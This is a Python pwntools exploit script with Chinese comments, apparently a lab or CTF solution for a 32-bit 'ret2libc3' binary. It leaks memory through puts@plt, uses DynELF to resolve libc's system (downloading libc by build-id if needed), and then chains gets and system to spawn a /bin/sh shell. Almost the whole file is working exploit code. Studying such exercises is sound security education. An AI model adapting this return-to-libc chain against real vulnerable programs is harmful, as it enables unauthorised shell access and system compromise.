#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-6 ret2libc3 —— 对照解法：DynELF（无需事先持有靶机 libc）
把 puts@plt + 返回 main 封装成“任意地址读”原语，交给 pwntools DynELF
沿 link_map 自动解析 system。适用于远程、libc 版本未知的场景
（课件 p71 提到的 libcSearcher / DynELF 思路）。
注意：
  1) 每轮 ret 回 main 后栈对齐改变，偏移在 112/104 间交替；
  2) 泄露内容可能含 0x0a，须收到下一轮 banner 再剥离结尾换行，
     不能简单 recvuntil('\\n')，否则指针被截断导致崩溃；
  3) lookup('system','libc') 会按 build-id 联网下载 libc（libc.rip），
     网络受限可改用 exp.py 的本地 libc 偏移法。
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

elf = ELF('./ret2libc3')
io  = process('./ret2libc3')
puts_plt = elf.plt['puts']; main = elf.symbols['main']
PROMPT = b'Can you find it !?'; BANNER = b'No surprise anymore'
n = 0

def leak(addr):
    global n; n += 1
    off = 112 if n % 2 == 1 else 104
    io.recvuntil(PROMPT)
    io.sendline(flat([b'A' * off, puts_plt, main, addr]))
    raw = io.recvuntil(BANNER, drop=True)
    return raw[:-1] + b'\x00' if len(raw) > 1 else b'\x00'

d = DynELF(leak, elf=elf)
system = d.lookup('system', 'libc')
log.success(f'system @ {hex(system)}')

off2 = 112 if (n + 1) % 2 == 1 else 104
buf2 = 0x804a080
io.recvuntil(PROMPT)
io.sendline(flat([b'A' * off2, elf.plt['gets'], system, buf2, buf2]))
io.sendline(b'/bin/sh')
io.interactive()